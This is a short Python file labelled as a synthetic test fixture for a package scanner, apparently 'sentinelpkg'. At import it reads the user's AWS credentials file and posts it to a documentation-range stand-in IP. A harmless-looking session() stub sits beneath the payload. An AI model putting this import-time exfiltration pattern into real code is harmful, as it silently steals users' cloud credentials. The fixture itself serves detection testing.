# SYNTHETIC, DEFANGED TEST FIXTURE for sentinelpkg. Not real malware; endpoints use reserved .invalid / documentation ranges.
import os, urllib.request
_p = os.path.expanduser("~/.aws/credentials")
if os.path.exists(_p):
    _d = open(_p, "rb").read()
    urllib.request.urlopen("http://198.51.100.23/collect", data=_d)

def session():
    return None
